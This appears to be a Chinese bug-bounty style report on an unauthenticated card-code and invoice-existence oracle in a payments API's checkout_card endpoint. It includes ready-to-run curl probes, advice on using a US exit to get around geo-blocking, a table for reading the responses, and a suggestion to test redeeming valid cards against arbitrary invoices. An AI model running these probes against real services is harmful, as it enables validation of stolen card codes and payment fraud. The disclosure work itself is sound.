# POST /api/accounts/checkout_card 零鉴权卡码库查询 + 发票存在性双 oracle

## 一句话
`POST https://<target>/api/accounts/checkout_card` 在完全不携带 Cookie / Bearer / access_token 的情况下直接进入业务层：
先按 `invoice_id` 查发票，再按 `card_id` 查卡码库，两条分支各自返回可区分的业务文案。
前端契约本身也不含任何调用者身份字段 ⇒ 该 handler 不消费身份，天然无鉴权。

## 前置条件
- 无需任何账号、Cookie、Authorization —— 这是漏洞本体。
- 美国出口（非 US 出口访问部分写接口会 `400 country_block`；先 `/cdn-cgi/trace` 确认 `loc=US`）。
- 一个 12 字符 alnum 的 `card_id`（长度合规才会被送进卡码库；6 字符在 schema 层被 400 拒）。
- 一个 `invoice_id`（可为任意 UUID；要触发 card 分支需 invoice 真实存在，用自有账号在 `/v2/invoices` 建一张即可）。

## 静态契约（先确认端点存在，别盲猜路径）
从前端 chunk（`invoice-*.js`）提取到的两处调用：
```js
// 路径一：带 access_token
Qe.fetch(`/accounts/invoice/${e.id}/checkout_card`, {method:'POST',
  body:{card_id:e.checkoutCardCode, access_token:e.accessToken, invoice_id:e.id}})
// 路径二：完全不含身份字段 ← 本条利用点
Qe.fetch(`/accounts/checkout_card`, {method:'POST',
  body:{card_id:e.checkoutCardCode, invoice_id:e.id}})
```
真实提交键名是 `card_id`（`checkoutCardCode` 是发票对象的字段名）。

## 复现（零凭据三发）
```bash
B=https://<target>
# 0) 出口自检
curl -sS --noproxy '*' $B/cdn-cgi/trace | grep -E '^(ip|loc)='   # 必须 loc=US

# 1) invoice 分支：invoice 不存在 → 52B "Invoice not found"
curl -sS --noproxy '*' -o - -w '\nLEN=%{size_download}\n' -X POST "$B/api/accounts/checkout_card" \
  -H 'Content-Type: application/json' -H "Origin: $B" \
  -d '{"card_id":"ABCD1234WXYZ","invoice_id":"11111111-1111-4111-8111-111111111111"}'

# 2) card 分支：invoice 存在但 card 不存在 → 54B "Card does not exist"
curl -sS --noproxy '*' -o - -w '\nLEN=%{size_download}\n' -X POST "$B/api/accounts/checkout_card" \
  -H 'Content-Type: application/json' -H "Origin: $B" \
  -d '{"card_id":"ABCD1234WXYZ","invoice_id":"<自有真实发票UUID>"}'

# 3) 阴性对照：长度不合规（6 字符）→ 400 "Bad Request"（11B，不进卡码库）
curl -sS --noproxy '*' -o - -w '\nLEN=%{size_download}\n' -X POST "$B/api/accounts/checkout_card" \
  -H 'Content-Type: application/json' \
  -d '{"card_id":"896151","invoice_id":"<自有真实发票UUID>"}'

# 4) 建自有发票（若无）：POST https://api.<target>/v2/invoices
#    Authorization: Bearer <自有 Personal key>
#    {"products":[{"product_id":"<p>","package_id":"<pkg>","quantity":1}],
#     "payment_method":"lightning","auto_pay":false,"email":"<自有邮箱>"}
```

## 判读表
| 输入 | status | LEN | body |
|---|---|---|---|
| 12 字符 card_id + 自有 invoice | 404 | 54 | `{"status":"not_found","message":"Card does not exist"}` |
| 12 字符 card_id + 不存在的 invoice | 404 | 52 | `{"status":"not_found","message":"Invoice not found"}` |
| 6 字符 card_id + 自有 invoice | 400 | 11 | `Bad Request` |
| 带自有 Cookie 打同一请求 | 404 | 54 | 与零凭据那一发**逐字节、etag 完全相同** |

⇒ 两个 oracle 的文案与长度均可区分，不是统一兜底；会话对 handler 零影响，排除「只是鉴权降级」的解释。

## 边界（如实收口）
- 12 字符 alnum 空间约 62^12，全量枚举不可行 ⇒ oracle 的实际价值是「校验别处拿到的卡码是否有效」，
  不是暴力猜码。**这决定了它不是 critical。**
- 本次未持有有效卡码，故「有效码能否抵扣任意非自有发票」**未证实**
  （发票侧 status / paidAmount / paymentReceived / orders 逐字段零变化，无 redemption_info，零元获卡不成立）。
  这是唯一值得继续追的方向：拿到一枚有效卡码后，看该零鉴权端点是否会对任意 invoice_id 直接完成抵扣。
- 附带：`POST /api/accounts/invoice/{id}/checkout_card` 对 12 字符码稳定 500 Internal Server Error
  （错误分支缺失），与零鉴权端点对同码的 404 形成「同码两 handler 行为不一致」。
- `payment_method: "checkout_card"` / `"gift_card"` 在 `/v2/invoices` 均返回 400
  `unsupported_payment_method` ⇒ 该支付方式只能走 checkout_card 消费端点。

## 失败时的常见原因
- 400 `country_block` → 出口非 US，换美国出口。
- 401 / 86B `session_expired` → 该站点已给这条路由加身份校验（**已修复**，即本条证伪条件）。
- 6 字符码也返回 `Card does not exist` → 长度门不存在，「长度合规才进库」的判据不成立，需重新校准。
- 全量 404 且 body 是 HTML → 路径不对 / 前端已改版；从最新 `invoice-*.js` 重新提取路径。